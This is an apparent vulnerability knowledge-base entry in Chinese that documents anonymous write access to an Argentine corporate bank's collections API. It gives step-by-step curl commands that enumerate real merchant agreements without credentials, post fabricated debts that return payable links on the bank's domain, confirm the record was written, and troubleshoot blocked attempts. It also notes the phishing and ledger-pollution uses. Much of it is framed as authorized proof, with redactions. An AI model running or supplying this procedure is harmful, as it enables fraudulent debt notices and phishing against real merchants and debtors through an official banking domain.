# OBE 收款 BFF publicacion-manual 匿名写入实证（201 + 可支付链接）

> 本条是 kb#1284（OBE cobros/recaudaciones BFF 整族缺失鉴权）的**写面实证补充**。
> kb#1284 只做到「空体 POST → 400 业务校验」的可达性证明；本条记录真正落库后的响应与支付页回显。
> 真实商户名/CUIT/token/identificador 均已脱敏。

## 0. 目标形态

- 企业网银 SPA：`https://<OBE_HOST>/obe/`
- 模块 BFF：`/obe/modulos/cobros/recaudaciones/api/v1.0/`
- 写端点：`/obe/modulos/cobros/recaudaciones/api/v1.0/publicacion-manual`
- 后端 .NET（FluentValidation 风格错误体），服务端以固定默认身份上下文出数，不校验会话
- legacy 网关 `/obe/api/cobros/publicacionDeDeuda/*` 仍正确 403（阴性对照）

## 1. 前置

1. 目标为 OBE 形态企业网银，443 可达，零账号/零 Cookie/零 Authorization
2. 本机有系统代理/fake-ip 时必须 `curl --noproxy '*'`（Python `trust_env=False`）
3. 限速 ≥3s（保守 3.5s）
4. **写面**：仅在明确授权范围内验证；只造 0.01 最小金额，保留 identificador 便于事后清理/告知

## 2. 匿名枚举可用商户 convenio

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  'https://<OBE_HOST>/obe/modulos/cobros/recaudaciones/api/v1.0/parametrias/convenios'
```

```json
[{"numero": <REDACTED_CUIT>, "descripcion": "<REDACTED_MERCHANT>"}]
```

判据：200 + JSON 数组，`numero` 为 11 位 CUIT，`descripcion` 为真实企业名。

## 3. 匿名发布虚假欠款

请求字段（来自公开前端 bundle）：

| 字段 | 含义 | 示例 |
|---|---|---|
| numeroConvenio | 商户 convenio | 匿名枚举所得 |
| tipoDocumentoDeudor | 证件类型 | 1 |
| numeroDocumentoDeudor | 债务人证件 | 合成值 |
| paisDocumentoDeudor | 国家码 | 80 |
| nombreDeudor | 债务人姓名 | 合成值 |
| mailDeudor | 邮箱 | 合成值 |
| numeroCelular | 手机号 | 合成值 |
| importe | 金额 | 0.01 |
| fechaVencimiento | 到期日 | 2026-12-31 |
| descripcion | 描述 | 任意 |

```bash
curl -sS --noproxy '*' -X POST \
  -H 'Content-Type: application/json' -H 'Accept: application/json' -A "$UA" \
  'https://<OBE_HOST>/obe/modulos/cobros/recaudaciones/api/v1.0/publicacion-manual' \
  --data '{
    "numeroConvenio": <CONVENIO>,
    "tipoDocumentoDeudor": 1,
    "numeroDocumentoDeudor": "<SYNTH_ID>",
    "paisDocumentoDeudor": 80,
    "nombreDeudor": "zz probe",
    "mailDeudor": "qa@example.com",
    "numeroCelular": "1100000000",
    "importe": 0.01,
    "fechaVencimiento": "2026-12-31",
    "descripcion": "zz probe"
  }'
```

命中：

```http
HTTP/1.1 201 Created
{"identificador": <REDACTED_ID>, "linkPago": "https://recaudaciones.<bank>/pago/publicacion?token=<REDACTED_TOKEN>"}
```

注意响应字段是 `linkPago`（不是 kb#1284 里前端推断的 `linkDePago`），URL 形如 `/pago/publicacion?token=`。

## 4. 验证真实落库

```bash
curl -sS --noproxy '*' -L 'https://recaudaciones.<bank>/pago/publicacion?token=<REDACTED_TOKEN>'
```

页面回显（匿名，无 Cookie）：

```text
<REDACTED_MERCHANT> (<REDACTED_CUIT>) / Convenio Nro. <CONVENIO>
<SYNTH_NAME> (<SYNTH_ID>) / Importe 0,01 / Fecha Vto 31/12/2026
Estado Conciliado / Moneda ARS
```

即：一条虚假债务已在真实商户名下落库，并生成银行官方域名下的可支付页面。

## 5. 边界与阴性对照（必做）

```bash
# 空体 → 400 业务校验（证明穿过认证层）
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data '{}' 'https://<OBE_HOST>/.../publicacion-manual'
# → 400 {"errors":{"numeroConvenio":["El número de convenio es obligatorio"]}}

# 不存在的 convenio + 完整字段 → 500 上游 Bad Request（未跨商户写入）
# legacy 路径 → 403
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://<OBE_HOST>/obe/api/cobros/publicacionDeDeuda/manual'
# → 403
```

结论：缺口只在新 per-module BFF；影响边界是「可向已存在商户发布虚假欠款」，不是任意跨商户写入。

## 6. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 401/403 | 打到 legacy `/obe/api/*` 或已修复 | 核对路径为新 BFF |
| 200 但 body 是 HTML | 本机代理 / SPA fallback | 加 `--noproxy '*'`，看 content-type |
| 500 ApiRestException Bad Request | convenio 不存在/上游拒绝 | 换匿名枚举到的真实 convenio |
| 429 / 连接重置 | 速率过高 | 间隔 ≥4s |

## 7. 影响评价

- 可冒充银行向真实债务人发送官方域名的虚假欠款链接（钓鱼/诈骗）
- 可批量污染商户应收台账
- 定级：high（已实证落库 + 可支付页）；若被授权进一步批量/跨商户利用，应升 critical